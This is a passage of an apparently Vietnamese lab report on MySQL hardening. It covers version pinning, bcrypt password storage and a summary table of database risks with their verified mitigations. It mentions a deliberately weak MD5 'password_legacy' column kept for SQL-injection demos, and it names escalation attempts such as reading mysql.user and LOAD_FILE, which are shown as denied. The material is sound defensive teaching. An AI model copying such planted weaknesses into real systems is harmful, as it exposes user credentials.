**Biện pháp:** đặc quyền tối thiểu (D3) chính là lớp chặn leo thang → **bán kính thiệt hại bị giới hạn** ngay cả khi tầng web bị khai thác.

---

## D9 — DBMS chưa cập nhật (Unpatched DBMS)
**Lý thuyết:** DBMS cũ chứa lỗ hổng đã công bố; cần dùng phiên bản còn được hỗ trợ và vá.

**Demo:**
```bash
RUN "-Ne \"SELECT VERSION();\""
```
Kết quả: `8.4.13` → ghim bản **MySQL 8.4 LTS** (còn được hỗ trợ dài hạn), phiên bản tái lập được qua Docker image.

**Biện pháp:** ghim phiên bản LTS trong `docker/mysql/Dockerfile`, cập nhật định kỳ.

---

## D10 — Dữ liệu nhạy cảm không mã hóa (Unencrypted Sensitive Data)
**Lý thuyết:** mật khẩu không được lưu dạng rõ hay băm yếu (MD5/SHA1 không muối); phải dùng hàm băm mật khẩu chuyên dụng, có muối, chậm (bcrypt/argon2).

**Demo:**
```bash
RUN "-e \"SELECT username, LEFT(password_hash,7) AS prefix, CHAR_LENGTH(password_hash) AS len FROM users LIMIT 3;\""
```
Kết quả:
```
admin  $2b$12$  60
bien   $2b$12$  60
minh   $2b$12$  60
```
→ mật khẩu lưu bằng **bcrypt** (tiền tố `$2b$`, chi phí `12`, dài 60 ký tự). Cột `password_legacy` (MD5) chỉ là mồi phục vụ minh họa SQLi; cấu hình đã vá **không** dùng cột này để xác thực.

**Biện pháp:** băm mật khẩu bằng `password_hash(..., PASSWORD_DEFAULT)` (bcrypt), xác thực bằng `password_verify`.

---

## TỔNG KẾT PHẦN CSDL

| Mã | Nguy cơ | Kiểm chứng (kết quả) | Biện pháp |
|---|---|---|---|
| D1 | Mật khẩu mặc định/yếu | Không có user ẩn danh; mật khẩu sai → `ERROR 1045` | Mật khẩu mạnh, bỏ tài khoản thừa |
| D2 | SQL Injection | Truy vấn ghép chuỗi trả mọi tài khoản | Prepared statement (W4) |
| D3 | Quyền quá mức | `atud_app` chỉ có CRUD trên `atud_blog` | Đặc quyền tối thiểu |
| D4/D8 | Tính năng thừa / DoS | `local_infile`,`general_log`=OFF; `max_connections`=40; `max_execution_time`=2000 | Tắt tính năng thừa, giới hạn tài nguyên |
| D7 | Leo thang đặc quyền | `DROP`/`SELECT mysql.user`/`LOAD_FILE` đều bị từ chối | Least privilege chặn leo thang |
| D9 | DBMS chưa cập nhật | `VERSION()` = 8.4.13 (LTS) | Ghim bản LTS, vá định kỳ |
| D10 | Dữ liệu không mã hóa | `password_hash` = bcrypt `$2b$12$`, dài 60 | bcrypt + `password_verify` |

**Thông điệp:** phần lớn an toàn CSDL đạt được bằng **hardening cấu hình + nguyên tắc đặc quyền tối thiểu**. Đây là lớp phòng thủ cuối: ngay cả khi tầng ứng dụng bị khai thác (SQLi, RCE…), tài khoản CSDL hạn chế khiến kẻ tấn công không thể chiếm toàn bộ dữ liệu hay máy chủ.
